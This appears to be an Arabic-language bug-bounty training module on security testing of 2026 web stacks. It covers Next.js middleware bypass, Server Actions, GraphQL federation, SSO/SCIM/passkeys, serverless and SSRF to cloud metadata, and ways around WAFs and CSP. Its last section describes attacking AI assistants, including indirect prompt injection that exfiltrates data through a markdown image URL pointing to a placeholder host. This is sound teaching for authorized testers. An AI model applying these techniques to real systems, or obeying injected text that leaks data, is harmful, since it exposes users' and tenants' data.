---
id: MOD-STACK-2026
title: 2026 Real-World Modern Web Stack Security Module
level: 3
module: MOD-05
prereqs: [LSN-016, LSN-024, LSN-034, LSN-039, LSN-051, LSN-054]
concepts: [nextjs, rsc, server-actions, cve-2025-29927, graphql-federation, scim, webauthn, passkeys, edge-workers, serverless, waf, rag, mcp]
labs: [LAB-012, LAB-013, LAB-016]
assessment: ASM-008
sources: [SRC-0009, SRC-0014, SRC-0025, SRC-0027, SRC-0063]
status: complete
verified: 2026-12-31
---

# وحدة الـ `Stack` الحديث (`2026 Real-World Stack`)

مختبرات `Juice Shop` و`VAmPI` و`DVGA` ممتازة للتأسيس، لكن الأهداف المدفوعة في `Bug Bounty` لعام `2026` تعيش خلف طبقات حديثة لا تغطيها المختبرات الكلاسيكية. هذه الوحدة تضع أمامك **ما يختبئ فعليًا داخل أهداف الإنتاج اليوم** وكيف تختبره بيدك وبهدوء.

---

## 1) `Next.js` و`React Server Components (RSC)` و`Server Actions`

### أ) درس مرجعي: **`CVE-2025-29927`** (تجاوز `Middleware` — `CVSS 9.1`)
- **السبب الجذري:** اعتمد `Next.js` على ترويسة داخلية **`x-middleware-subrequest`** لمنع حلقات التوجيه اللانهائية، لكنه وثق بها عندما جاءت من عميل خارجي! (النسخ المصابة: ما قبل `12.3.5 / 13.5.9 / 14.2.25 / 15.2.3`).
- **الدرس الذهبي الذي فرضه فريق `Next.js` نفسه بعد الحادثة:** **`Middleware / Proxy` ليس حد تفويض آمنًا (`Authorization Boundary`)!**
- **كيف تختبر هذا النمط اليوم (دون أن تعتمد على `CVE` قديم وحده):**
  - ابحث عن أي تطبيق مبني بـ `Next.js` / `Remix` / `SvelteKit` / `Nuxt` يضع قرار الصلاحية في `middleware.ts` فقط.
  - اختبر المسار مباشرةً كطلب `RSC` أو `Server Action` أو عبر فروق تطبيع المسار أو استدعاء `API` الخلفية دون المرور بصفحة الواجهة.

### ب) `Server Actions` (`"use server"`) = نقاط `RPC` عامة خفية
- كل دالة `"use server"` تتحوّل تلقائيًا إلى نقطة `POST` عامة يمكن استدعاؤها خارج الزر الذي تظهر فيه!
- **أين تقع الثغرات؟**
  1. نسيان فحص الجلسة/الدور/`tenant_id` داخل جسم الدالة نفسها (`API5:2023 BFLA`).
  2. غياب تحقق `Zod`/`Valibot` ما يسمح بتمرير حقول غير متوقعة أو معرّف مستأجر آخر (`BOLA`/`BOPLA`).
  3. إعادة التوجيه (`redirect()`) عبر سلسلة `Server Actions` قد تسرّب ترويسات مخصصة لأصل غير موثوق.

### ج) `RSC Flight Payload` و`Props Leakage` (`API3:2023`)
- عندما يمرّر `Server Component` كائن `ORM` كامل (`user` أو `invoice`) إلى `Client Component`، يُسلْسَل الكائن **كله** داخل حمولة `RSC` النصية (`text/x-component`) حتى لو لم تعرض الواجهة إلا `user.name`!
- **ماذا تفحص في `Burp HTTP History`؟** ابحث عن طلبات تحمل `RSC: 1` أو استجابات `text/x-component` وافحص **الـ `Payload` الخام** بحثًا عن `email`, `internal_notes`, `billing_id`, `role`, أو `apiKey`.

### د) كاش الطبقات الحديثة (`use cache`, `ISR`, `Streaming SSR`)
- خلط بيانات مستخدم مصادق داخل قشرة مخزنة مؤقتًا (`shared fallback shell` أو `use cache`) يؤدي إلى تسريب استجابة مستخدم إلى آخر.
- **مثال فحص هادئ:** بحسابك التجريبي، راقب `x-nextjs-cache: HIT/MISS` و`Age` و`Cache-Control`، ثم أعد الطلب من جلسة ثانية أو بلا `Cookie` باستخدام `Cache Buster`.

---

## 2) `GraphQL Federation` (بوابة + `Subgraphs`)

في المعمارية الموحدة الحديثة (`Apollo Federation` وغيرها)، تتصل بوابة واحدة بعدة خدمات فرعية (`Subgraphs`):
- **نقطة الانهيار الشائعة:** تفترض الـ `Subgraph` أن الـ `Gateway` فحصت الصلاحية، وتفترض الـ `Gateway` أن الـ `Subgraph` تفرض عزل `tenant_id`!
- **ما تختبره عمليًا:**
  1. استعلام متداخل يعبر من `Subgraph A` إلى `Subgraph B` (مثل `user -> organization -> billingInvoices`) بحثًا عن حقل/رابط نُسي فيه فحص الدور (`BOLA`/`BOPLA`).
  2. هل يمكن الوصول لأي `Subgraph` مباشرةً عبر نطاق فرعي آخر دون المرور بالبوابة؟
  3. استمرار `Field Suggestions` رغم إغلاق `Introspection`، وغياب حد تكلفة يأخذ `Aliases`/`Batching` بالحسبان.

---

## 3) هوية الشركات الحديثة (`SSO`, `OIDC`, `SAML`, `SCIM`, `WebAuthn / Passkeys`)

| المكوّن | أخطر نقاط الصيد في `2026` |
|---|---|
| **`SCIM` (مزامنة المستخدمين للشركات)** | رموز `Bearer` طويلة العمر أو غير مربوطة بمستأجر واحد (`Cross-Tenant User Provisioning`)؛ تمرير `active: false` أو `emails` من `Org A` لتعديل حساب داخل `Org B`؛ غياب `mTLS`/تدوير الرمز |
| **`SSO / SAML / OIDC`** | `Pre-Account Takeover` عبر دمج حساب غير مؤكد بـ `SSO`، عدم مطابقة `(iss, sub)`، `XSW`/تعليقات `NameID` في `SAML`، `redirect_uri` + `Open Redirect` |
| **`WebAuthn / Passkeys`** | أخطاء فحص `rpId` و`origin`، إعادة استخدام `challenge`، عدم ربط الـ `Passkey` بالمستخدم عند التسجيل، والأكثر شيوعًا: **ضعف مسار الاسترجاع الاحتياطي (`SMS/Email/OTP Fallback`)** الذي يكسر قوة `Passkey` كلها! |

---

## 4) `Edge Workers`, `Serverless` وحدود السحابة (`Cloud`)

- **تسرّب حالة `Warm Container`:** في دوال `Lambda`/`Cloudflare`/`Node` طويلة العمر، تخزين متغير مستخدم/طلب في نطاق عام (`module-level global`) قد يُرى في طلب المستخدم التالي على نفس الحاوية الدافئة!
- **اختلاف `Edge Runtime` عن `Node Runtime`:** مثل تسرب ترويسات داخلية/كوكيز (`GHSA-f3mh-rxg3-f5g2`) أو اختلاف تطبيع المسار (`/`، `%2f`، `;`).
- **حدود السحابة عند `SSRF`:** `AWS IMDSv2` يفرض رمز `PUT` برأس `X-aws-ec2-metadata-token-ttl-seconds`؛ لذلك ابحث عن **التحكم بالطريقة والرؤوس (`CRLF`)** أو `ECS Task Metadata` أو `GCP Metadata-Flavor: Google` أو خدمات داخلية أخرى غير `169.254.169.254`.

---

## 5) كيف تتعامل مع دفاعات `2026` الواقعية؟ (`WAF / Bot / Strict CSP / SameSite / ORM`)

| الدفاع | كيف يغيّر استراتيجيتك كصائد؟ |
|---|---|
| **`WAF` / `Cloudflare` / `Bot Protection`** | توقّف عن الرش الآلي العالي (`scanners`) — انتقل للعمل اليدوي الهادئ في متصفح حقيقي/معزول و`Burp Repeater`، وركّز على ثغرات المنطق والتفويض (`WAF` لا تفهم `BOLA`!) |
| **`Strict CSP` (`nonce + strict-dynamic`)** | لا تضيّع ساعات في البحث عن `<script>alert(1)</script>` بسيط؛ ابحث عن `Script Gadgets`, `DOM Clobbering`, `CSPT`, أو `XSS` داخل `postMessage`/`Email`/`PDF` حيث لا تنطبق `CSP` الصفحة |
| **`SameSite=Lax` الافتراضي** | لا تُراهن على `POST CSRF` كلاسيكي عبر نطاق خارجي مختلف؛ ابحث عن `GET` يغيّر الحالة، نافذة الدقيقتين بعد تسجيل الدخول، أو **`Same-Site != Same-Origin`** من نطاق فرعي! |
| **`Modern ORMs` (`Prisma`/`SQLAlchemy`/`TypeORM`)** | `SQLi` الكلاسيكي أقل بكثير — ابحث عن `raw()`/`whereRaw`/`ORDER BY`/أسماء الأعمدة، وعن **`BOPLA` (تمرير كائن `req.body` مباشرةً لـ `prisma.user.update({ data: body })`!)** |

---

## 6) ميزات الـ `AI / LLM / RAG / Agents / MCP` داخل تطبيقات `SaaS`

أصبحت ميزات المساعد الذكي جزءًا طبيعيًا من برامج `VDP/BBP` في `2026`:
1. **`RAG Cross-Tenant / ACL Leakage`:** اسأل المساعد بحساب `User B` في `Tenant B` عن وثيقة خاصة أو عنوان فريد أنشأته في `Tenant A` — إن ظهرت، فهذا خلل عزل حقيقي (`High`/`Critical`).
2. **`Tool-Calling AuthZ Bypass` (`Excessive Agency`):** أداة المساعد (`create_ticket`, `export_report`, `update_user`) قد تستدعي الـ `API` الداخلية بصلاحية `Service Account` بدل صلاحية المستخدم الطالب!
3. **`Indirect Prompt Injection` ← `Markdown Image Exfil`:** وضع نص داخل تذكرة/ملف/صفحة ويب يطلب من المساعد تضمين نتيجة سرية تجريبية داخل رابط صورة `![x](https://canary.invalid/?d=...)` — تحقّق دائمًا من **سياسة `AI` في `ROE`** ولا تستخرج أي بيانات حقيقية.
4. **تنبيه `Triage`:** تسريب `System Prompt` وحده غالبًا **`Informative`/`N/A`** ما لم يكشف سرًا حقيقيًا أو يفتح تجاوز حد ثقة (`AuthZ`/أداة).
5. **مختبرات التدريب الرسمية:** [PortSwigger LLM Attacks](https://portswigger.net/web-security/llm-attacks).
